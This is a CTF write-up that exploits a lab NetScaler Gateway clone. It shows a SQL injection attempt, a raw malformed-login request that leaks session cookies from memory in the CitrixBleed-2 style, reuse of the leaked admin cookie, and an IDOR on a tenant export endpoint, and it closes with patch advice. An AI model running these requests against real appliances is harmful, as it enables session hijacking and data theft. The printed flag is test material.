# Gateway Writeup | ReCTF 2026

Category: Web
Difficulty: Medium

Gateway is a NetScaler Gateway login page, the VPN appliance kind. the server header says `NSGW14.1 Python/3.12.16` and the footer says build 43.56. if that version number means nothing to you yet, it will in a second.

## First look

it's a login page, but the card on the right spills the admin surface for free,

```
Admin console: /admin/tenants, /admin/export?tenant=N
Tenants: 3 configured
```

![gateway login](screenshots/01-login.png)

touching `/admin/tenants` or `/admin/export` without a session just 302s back to `/`. so i need a session, and specifically an admin one.

the hint says it was freshly patched to 14.1-43.56 but still "answers a malformed login with more than it should". i'll be honest, my first instinct was sql injection. i tried `' OR '1'='1'--` in the username with an empty password and actually got a cookie back,

```
Initialized=1
NSC_AAA=dc75e2ce2077d21c8f27c5f278b5755c; path=/
```

so naturally i stuffed that into my cookies and hit `/admin/tenants`. nope, straight back to `/`. that NSC_AAA is just a low-priv gateway session, it doesnt mean anything to the admin console. dead end, but it taught me what a normal session cookie looks like.

back to that hint. "freshly patched to 14.1-43.56" plus "answers a malformed login with more than it should" is pointing dead at CitrixBleed-2 (CVE-2025-5777), the family where a malformed login makes the appliance over-read memory and prepend it to the response.

## A normal login first

a normal post just initializes a session, nothing interesting,

```
$ curl -s -i -X POST http://localhost:8110/p/u/doAuthentication.do -d 'login=guest&passwd=guest'
HTTP/1.0 200 OK
Set-Cookie: NSC_AAA=34a8b95bf23d2d929d24e38d62822f38; Path=/

Initialized=1
NSC_AAA=34a8b95bf23d2d929d24e38d62822f38; path=/
```

thats `Initialized=1` and a fresh guest cookie. normal. now break it.

## The malformed login

the trick is sending a body with no `=` in it at all. the parser expects `key=value` pairs, so a lone token walks it off the end of the buffer, and it formats whatever is sitting in adjacent memory into the response. a raw POST with the body `login` (Content-Length 5),

```
$ printf 'POST /p/u/doAuthentication.do HTTP/1.1\r\nHost: localhost:8110\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 5\r\nConnection: close\r\n\r\nlogin' | nc localhost 8110
HTTP/1.0 200 OK
Content-Type: text/plain
Content-Length: 271

Initialized=0
; GET / HTTP/1.1; Accept: text/html; POST /p/u/doAuthentication.do; NSC_AAA=36aaafb7c030a9f1b9f549bea1d72e40; POST /p/u/doAuthentication.do; NSC_AAA=36aaafb7c030a9f1b9f549bea1d72e40; ...
```

instead of `Initialized=1` we get `Initialized=0` and then ~200 bytes of appliance memory, a little pool of recent AAA request records that rotates every request. each record looks like,

```
NSC_AAA=<32 hex>; user=<name>; <METHOD> <path>;
```

voila, memory overread. the cookies are just lying there in the response.

![malformed login leak](screenshots/02-malformed-leak.png)

## Fishing out the admin session

so i sent the malformed login a bunch of times and scraped every `NSC_AAA` out of the responses. most of them are my own `user=guest` records, which are useless. but one record stood out because it has no `user=` field at all,

```
POST /p/u/doAuthentication.do; NSC_AAA=36aaafb7c030a9f1b9f549bea1d72e40;
```

small side story, i genuinely went back and forth on this one. the record right next to it said `user=guest`, so at first i assumed this cookie was also just a guest session (my deepseek chat was very confident it was a guest cookie too and kept telling me to look for `NSC_USER`/`NSC_TASS`). but the thing is, that `user=guest` was just adjacent memory, it belonged to a different record. this token has no user field because its the internal/admin session, it only ever shows up here in the leak. so i just tried it,

```
$ curl -s -H 'Cookie: NSC_AAA=36aaafb7c030a9f1b9f549bea1d72e40' http://localhost:8110/admin/tenants
```

and we're in the admin console, scoped to tenant 1 (ops-internal),

```
1  ops-internal                 gold        /admin/export?tenant=1
2  field-services               silver      /admin/export?tenant=2
3  acquisition-due-diligence    restricted  /admin/export?tenant=3
```

![admin tenants](screenshots/03-admin-tenants.png)

turns out the leaked cookie was the admin one all along. trust the leak, not the memory next to it.

## Tenant scope bypass

the session is scoped to tenant 1, but tenant 3 is the restricted `acquisition-due-diligence` one, and that's clearly where the goods are. so does the export endpoint actually check my scope? lets find out,

```
$ curl -s -H 'Cookie: NSC_AAA=36aaafb7c030a9f1b9f549bea1d72e40' 'http://localhost:8110/admin/export?tenant=3'
...
<pre>rectf26{0v3rr34d_t0_s3ss10n_t0_1d0r}</pre>
```

![tenant 3 export](screenshots/04-export-flag.png)

nope, no scope check at all. plain IDOR on the `tenant` parameter.

```
rectf26{0v3rr34d_t0_s3ss10n_t0_1d0r}
```

and again the flag spells out the chain, overread to session to idor. two bugs stacked, the memory overread hands you a privileged token, and the export endpoint lets that token read any tenant it wants.

## Patching

two separate fixes, one per bug. first, the overread, zero/initialize that login buffer properly so a malformed body cant make the parser read past it (the actual CVE fix). second, the IDOR, the export endpoint has to check that your session is actually allowed to touch the tenant you asked for, not just that you have a valid admin cookie. fixing only one of these still leaves you owned, so do both.
